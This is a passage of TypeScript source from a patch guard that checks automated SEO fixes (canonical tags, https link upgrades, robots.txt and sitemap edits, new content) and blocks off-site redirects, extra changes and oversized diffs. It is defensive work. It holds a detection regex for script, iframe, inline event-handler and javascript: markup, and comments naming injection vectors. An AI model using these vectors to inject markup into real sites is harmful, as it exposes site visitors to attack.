    // single edit this rule can make. So the origin check is NOT optional:
    // without one there is nothing to compare against, and the party that
    // supplies the patch is the party that supplies the URL it comes from — a
    // single unparseable `source.url` used to switch the check off entirely.
    if (!expectOrigin) {
      violations.push({
        path,
        reason:
          `${ruleId} inserts a link that redirects search engines, so it needs the page's own ` +
          `address to check against, and this finding carried none`,
        evidence: path,
      });
      return;
    }
    for (const tag of c.tags) {
      const href = /href=["']([^"']+)["']/i.exec(tag)?.[1] ?? '';
      if (!sameSite(href, expectOrigin)) {
        violations.push({
          path,
          reason: `the canonical points at ${href}, which is not this site (${expectOrigin})`,
          evidence: tag.slice(0, 160),
        });
        return;
      }
    }

    const badPoint = insertionPointIsSound(c.masked, MASK);
    if (badPoint) {
      violations.push({
        path,
        reason: `the tag is inserted ${badPoint}, which is not where a canonical belongs`,
        evidence: badPoint,
      });
      return;
    }

    // Everything that is not the inserted tag must be identical. The mask is
    // removed only here, and only because the tag genuinely is new.
    const rest = comparable(c.masked.split(MASK).join(''));
    if (rest !== comparable(before)) {
      violations.push({
        path,
        reason: `the patch changes the page as well as inserting the tag ${ruleId} adds`,
        evidence: firstDifference(comparable(before), rest),
      });
    }
    return;
  }

  // THE CONTROL. Masks stay in place, so a tag's POSITION is compared too, and
  // whitespace is not collapsed. An <iframe>, a <base href>, a meta refresh, a
  // credential form — none has to be recognised as dangerous. They only have
  // to fail to be absent.
  if (comparable(b.masked) !== comparable(c.masked)) {
    violations.push({
      path,
      reason: `the patch changes the page outside the tags ${ruleId} may touch (it ${rule.does})`,
      evidence: firstDifference(comparable(b.masked), comparable(c.masked)),
    });
    return;
  }

  let edits = 0;
  for (let i = 0; i < b.tags.length; i++) {
    const wasThere = b.tags[i]!;
    const now = c.tags[i]!;
    if (wasThere === now) continue;
    edits += 1;
    // The only permitted difference is this rule's one attribute — added, or
    // rewritten. Rewriting matters: replacing a useless `alt="image"` with a
    // real description is the commonest image-alt fix there is, and v2 could
    // not express it.
    const attr = rule.attribute;
    if (!attr.test(now) || !sameApartFromAttribute(wasThere, now, attr)) {
      violations.push({
        path,
        reason: !attr.test(now)
        ? `the patch REMOVES the attribute ${ruleId} exists to add (it ${rule.does})`
        : `the patch changes a tag beyond the attribute ${ruleId} adds (it ${rule.does})`,
        evidence: now.slice(0, 160),
      });
      continue;
    }
    // CVL-151. Reached only once the tag is otherwise identical, which is
    // exactly when the generic check has nothing left to say and the value is
    // the only thing that moved.
    // `attr` must never carry the `g` flag: `exec` after `test` would resume
    // from `lastIndex` and could return null, silently skipping the check
    // below. Every rule builds it with `'i'` alone and 314 pins that, because
    // a control that stops running without failing is the shape this whole
    // file exists to refuse. The `undefined` branch is what TypeScript needs
    // and what would catch it if the pin were ever removed.
    const written = attr.exec(now)?.[0];
    if (rule.valueAllowed && written !== undefined && !rule.valueAllowed.test(written)) {
      violations.push({
        path,
        // Wording matters here because it reaches a reviewer: the old text
        // ("writes an <rule> value...") was both ungrammatical and wrong for a
        // patch that wrote the attribute with NO value at all, which this
        // rejects too.
        reason: `the patch writes the ${ruleId} attribute in a form this rule never produces (it ${rule.does})`,
        evidence: written.trim().slice(0, 160),
      });
    }
  }
  if (edits === 0) {
    violations.push({ path, reason: 'the patch changes nothing, so there is nothing to propose', evidence: path });
  } else if (edits > rule.maxEdits) {
    violations.push({
      path,
      reason: `the patch rewrites ${edits} tags; this rule rewrites at most ${rule.maxEdits}`,
      evidence: path,
    });
  }
}

/** Captures an attribute's value across the three quote styles HTML permits. */
const ATTR_VALUE_CAPTURE = (name: string) =>
  new RegExp(`\\s${name}\\s*=\\s*(?:"([^"]*)"|'([^']*)'|([^\\s>]+))`, 'i');

/**
 * CVL-93 — the same masking control as `checkTagRule`, plus a check that
 * check does not need: WHAT the value became, not just THAT nothing else did.
 * `https-upgrade` is the only rule that changes an attribute's VALUE rather
 * than adding or rewriting it wholesale, and a value is where a redirect
 * lives — the canonical rule's `sameSite`/`expectOrigin` check exists for the
 * identical reason, applied here to `href` instead of a `<link>`.
 */
function checkAttrUpgradeRule(
  path: string,
  before: string,
  content: string,
  rule: AttrUpgradeRule,
  ruleId: string,
  violations: GuardViolation[],
  expectOrigin: string | undefined,
): void {
  const b = maskTags(before, rule.tag);
  const c = maskTags(content, rule.tag);

  if (comparable(b.masked) !== comparable(c.masked)) {
    violations.push({
      path,
      reason: `the patch changes the page outside the tags ${ruleId} may touch (it ${rule.does})`,
      evidence: firstDifference(comparable(b.masked), comparable(c.masked)),
    });
    return;
  }

  const valueOf = ATTR_VALUE_CAPTURE('href');
  let edits = 0;
  for (let i = 0; i < b.tags.length; i++) {
    const wasThere = b.tags[i]!;
    const now = c.tags[i]!;
    if (wasThere === now) continue;
    edits += 1;

    const oldMatch = valueOf.exec(wasThere);
    const newMatch = valueOf.exec(now);
    valueOf.lastIndex = 0;
    if (!oldMatch || !newMatch) {
      violations.push({
        path,
        reason: `the patch changes a tag beyond the attribute ${ruleId} rewrites (it ${rule.does})`,
        evidence: now.slice(0, 160),
      });
      continue;
    }
    // Everything OUTSIDE the attribute's value must be byte-identical — same
    // guard `checkTagRule` applies to a whole attribute, narrowed here to the
    // value alone, since this rule's whole point is that only the value moves.
    const stripValue = (tag: string) => tag.replace(rule.attribute, (m) => m.replace(/=.*/s, '='));
    if (stripValue(wasThere) !== stripValue(now)) {
      violations.push({
        path,
        reason: `the patch changes a tag beyond the attribute ${ruleId} rewrites (it ${rule.does})`,
        evidence: now.slice(0, 160),
      });
      continue;
    }

    const oldValue = oldMatch[1] ?? oldMatch[2] ?? oldMatch[3] ?? '';
    const newValue = newMatch[1] ?? newMatch[2] ?? newMatch[3] ?? '';
    if (!oldValue.startsWith('http://') || newValue !== `https://${oldValue.slice('http://'.length)}`) {
      violations.push({
        path,
        reason: `${ruleId} only upgrades the scheme from http:// to https://, and this patch changes more than the scheme`,
        evidence: `${oldValue} -> ${newValue}`.slice(0, 160),
      });
      continue;
    }
    if (!expectOrigin || !sameSite(newValue, expectOrigin)) {
      violations.push({
        path,
        reason: expectOrigin
          ? `the link points at ${newValue}, which is not this site (${expectOrigin})`
          : `${ruleId} rewrites a link's destination, so it needs the page's own address to check against, and this finding carried none`,
        evidence: newValue.slice(0, 160),
      });
    }
  }
  if (edits === 0) {
    violations.push({ path, reason: 'the patch changes nothing, so there is nothing to propose', evidence: path });
  } else if (edits > rule.maxEdits) {
    violations.push({
      path,
      reason: `the patch rewrites ${edits} tags; this rule rewrites at most ${rule.maxEdits}`,
      evidence: path,
    });
  }
}

/**
 * Line rules for the two formats with no tags to mask. ORDER IS PART OF IT: a
 * reviewer moved `Disallow: /private` out of the wildcard group and into
 * Googlebot's while removing the catastrophic line, and v2's order-free
 * multiset saw a legal edit. The untouched lines must appear in the same
 * SEQUENCE in both versions, not merely be present in both.
 */
function checkLineRule(
  path: string,
  before: string,
  content: string,
  rule: LineRule,
  violations: GuardViolation[],
  expectOrigin?: string,
  budget?: DiffBudget,
): void {
  const lines = (text: string) => text.split('\n').map((l) => l.trim()).filter((l) => l !== '');
  const b = lines(before);
  const c = lines(content);

  // A real longest-common-subsequence, not a positional walk over a multiset.
  // The first attempt mis-assigned repeated lines: a pretty-printed sitemap
  // carries `<url>` on many lines, so adding one entry made the FIRST `<url>`
  // look like the addition and everything after it look reordered.
  const MAX_LINES = 5000;
  if (b.length > MAX_LINES || c.length > MAX_LINES) {
    violations.push({
      path,
      reason: `the file is longer than ${MAX_LINES} lines, which this guard will not diff`,
      evidence: path,
    });
    return;
  }

  // CVL-215 — the cost is the PRODUCT, and only each side was bounded.
  // 4999x5000 measured at 845ms and ~192MB, synchronously, on a file size the
  // untrusted producer chooses.
  //
  // Trim the common prefix and suffix first. Every fix these rules produce is
  // a change in one place, so this normally leaves nothing to diff at all: a
  // sitemap append is 17 million cells before the trim and none after. It is
  // safe for an LCS — a trimmed line is identical on both sides, so it can
  // appear in neither `added` nor `removed`, and the `moved` check below is
  // unaffected.
  let lo = 0;
  while (lo < b.length && lo < c.length && b[lo] === c[lo]) lo++;
  let hi = 0;
  while (hi < b.length - lo && hi < c.length - lo && b[b.length - 1 - hi] === c[c.length - 1 - hi]) hi++;
  const bs = b.slice(lo, b.length - hi);
  const cs = c.slice(lo, c.length - hi);

  // What is left is the span between the first and last difference, and THAT
  // is what gets bounded. The ceiling is deliberate and named: a patch whose
  // changes sit more than ~1,200 lines apart is refused rather than diffed.
  // No rule registered today produces one — `sitemap-line` appends and
  // `robots-disallow` moves at most three lines — and refusing is the right
  // way for a guard to be wrong.
  const cells = (bs.length + 1) * (cs.length + 1);
  if (cells > MAX_DIFF_CELLS) {
    violations.push({
      path,
      reason: 'the changes in this file are too far apart in the file for this guard to diff',
      evidence: path,
    });
    return;
  }
  // And a per-file bound alone still let one verdict pay it once per file:
  // three sitemaps at the cap was ~2.5s and ~0.5GB in a single call.
  if (budget) {
    budget.cells -= cells;
    if (budget.cells < 0) {
      violations.push({
        path,
        reason: 'this verdict has already spent what this guard will spend on diffing one patch',
        evidence: path,
      });
      return;
    }
  }

  const w = cs.length + 1;
  const lcs = new Int32Array(cells);
  for (let x = bs.length - 1; x >= 0; x--) {
    for (let y = cs.length - 1; y >= 0; y--) {
      lcs[x * w + y] = bs[x] === cs[y]
        ? lcs[(x + 1) * w + y + 1]! + 1
        : Math.max(lcs[(x + 1) * w + y]!, lcs[x * w + y + 1]!);
    }
  }
  const added: string[] = [];
  const removed: string[] = [];
  let i = 0;
  let j = 0;
  while (i < bs.length && j < cs.length) {
    if (bs[i] === cs[j]) {
      i++;
      j++;
    } else if (lcs[(i + 1) * w + j]! >= lcs[i * w + j + 1]!) {
      removed.push(bs[i++]!);
    } else {
      added.push(cs[j++]!);
    }
  }
  while (i < bs.length) removed.push(bs[i++]!);
  while (j < cs.length) added.push(cs[j++]!);

  // An LCS preserves order by construction, so a line that MOVED shows up as
  // both added and removed rather than as a silent relocation. That is how a
  // reviewer walked `Disallow: /private` from the wildcard group into
  // Googlebot's while removing the catastrophic line.
  const moved = added.filter((l) => removed.includes(l));
  if (moved.length > 0) {
    violations.push({
      path,
      reason: 'the patch moves a line it did not add or remove',
      evidence: moved[0]!.slice(0, 160),
    });
    return;
  }
  if (added.length === 0 && removed.length === 0) {
    violations.push({ path, reason: 'the patch changes nothing, so there is nothing to propose', evidence: path });
    return;
  }

  const check = (ls: string[], allowed: RegExp[], max: number, dir: 'adds' | 'removes') => {
    if (ls.length > max) {
      violations.push({
        path,
        // CVL-215: the max carried no unit, and beside "it adds a URL to the
        // sitemap" that read as 250 URLs. `maxAdded` counts LINES, and a
        // pretty-printed entry spends three or four of them, so the real
        // ceiling is about a third of what the sentence implied. This is the
        // ticket's second option — say lines in the copy — taken over
        // counting entries deliberately: the number is a security bound on a
        // guard, and loosening a bound to fix a wording defect is the larger
        // change of the two.
        reason: `the patch ${dir} ${ls.length} lines; this rule ${dir} at most ${max} lines (it ${rule.does})`,
        evidence: ls[0] ?? '',
      });
      return;
    }
    for (const line of ls) {
      if (allowed.some((re) => re.test(line))) continue;
      violations.push({
        path,
        reason: `the patch ${dir} a line this rule does not produce (it ${rule.does})`,
        evidence: line.slice(0, 160),
      });
    }
  };
  check(added, rule.added, rule.maxAdded, 'adds');
  check(removed, rule.removed, rule.maxRemoved, 'removes');

  // A sitemap entry pointing off-site is the same class of edit as an off-site
  // canonical, and it was accepted unchecked: a reviewer added a competitor's
  // URL to a customer's sitemap and the shape check was satisfied.
  for (const line of added) {
    // Same class of edit either way: a `<loc>` in a sitemap.xml body, or a
    // `Sitemap:` directive in robots.txt (CVL-93) — both point somewhere, and
    // an off-site target is the same hole either format lets through.
    const loc = /<loc>\s*([^<\s]+)\s*<\/loc>/i.exec(line)?.[1] ?? /^Sitemap:\s*(\S+)$/i.exec(line)?.[1];
    if (!loc) continue;
    if (!expectOrigin || !sameSite(loc, expectOrigin)) {
      violations.push({
        path,
        reason: expectOrigin
          ? `the sitemap entry points at ${loc}, which is not this site (${expectOrigin})`
          : 'a sitemap entry needs the site it belongs to, and this finding carried none',
        evidence: line.slice(0, 160),
      });
    }
  }
}

/**
 * Content rules need no `before` -- a brand-new page has none to diff, and
 * that is the expected case, not a degraded one. What travels instead is a
 * scan for markup a markdown pipeline could still execute: content-loop's own
 * four gates (brief/slop/citation/fidelity) verify the FACTS; this is the
 * only check standing between attacker-influenceable citation text and a live
 * repo, the same seam CVL-88 exists for.
 */
const DANGEROUS_MARKUP = /<script\b|<iframe\b|\son[a-z]+\s*=\s*["']|javascript:/i;

function checkContentRule(path: string, content: string, rule: ContentRule, violations: GuardViolation[]): void {
  const match = DANGEROUS_MARKUP.exec(content);
  if (match) {
    violations.push({
      path,
      reason: `the content carries markup this rule never publishes (it ${rule.does})`,
      evidence: match[0].slice(0, 160),
    });
  }
}

/**
 * Judge one candidate patch under one registered rule.
 *
 * Pure and deterministic — no clock, no network, no filesystem — so a verdict
 * is reproducible from the patch alone, which is what makes it defensible when
 * an owner asks why we refused.
 */
export function guardPatch(
  ruleId: string,
  files: GuardedPatchFile[],
  /** The origin of the page the finding was made against. When given, a
   * canonical must point at it. */
  expectOrigin?: string,
): GuardVerdict {
  const violations: GuardViolation[] = [];
  const notes: string[] = [];
  const rule = FIX_RULES[ruleId];
  const verdict = (tier: GuardTier): GuardVerdict => ({
    ruleId,
    allowed: tier === 'allow',
    tier,
    violations,
    notes,
  });

  if (!rule) {
    violations.push({
      path: '',
      reason: `"${ruleId}" is not a registered fix rule, so nothing may be proposed under it`,
      evidence: ruleId,
    });
    return verdict('block');
  }
  if (files.length === 0) {
    violations.push({ path: '', reason: 'the patch carries no files', evidence: '' });
    return verdict('block');
  }

  let unreadable = false;
  // CVL-215: one budget for the whole verdict, not one per file.
  const budget: DiffBudget = { cells: MAX_VERDICT_CELLS };

  for (const f of files) {
    if (!pathAllowed(f.path)) {
      violations.push({ path: f.path, reason: 'the delivery seam forbids this path', evidence: f.path });
      continue;
    }
    const normalised = normalisePath(f.path)!;
    if (!rule.paths.some((re) => re.test(normalised))) {
      violations.push({
        path: f.path,
        reason: `outside the paths ${ruleId} may touch (it ${rule.does})`,
        evidence: f.path,
      });
      continue;
    }
    // A content rule has no `before` to diff against — a brand-new page is
    // its normal case, not a degraded one — so it is judged on its own bytes
    // and never routes through the unreadable/review path below.
    if (rule.kind === 'content') {
      if (f.content.includes(MASK)) {
        violations.push({
          path: f.path,
          reason: "the file contains this guard's own marker, so it cannot be judged safely",
          evidence: MASK,
        });
        continue;
      }
      checkContentRule(f.path, f.content, rule, violations);
      continue;
    }

    if (f.before === undefined) {
      unreadable = true;
      continue;
    }
    if (f.content.includes(MASK) || f.before.includes(MASK)) {
      violations.push({
        path: f.path,
        reason: "the file contains this guard's own marker, so it cannot be judged safely",
        evidence: MASK,
      });
      continue;
    }

    if (rule.kind === 'tag') {
      checkTagRule(f.path, f.before, f.content, rule, ruleId, violations, expectOrigin);
    } else if (rule.kind === 'attr-upgrade') {
      checkAttrUpgradeRule(f.path, f.before, f.content, rule, ruleId, violations, expectOrigin);
    } else {
      checkLineRule(f.path, f.before, f.content, rule, violations, expectOrigin, budget);
    }
  }

  if (violations.length > 0) return verdict('block');
  if (unreadable) {
    notes.push(
      'at least one file arrived without the version it replaces, so there is no diff to match ' +
        'against the rule that proposed it — a person has to read this one',
    );
    return verdict('review');
  }
  return verdict('allow');
}
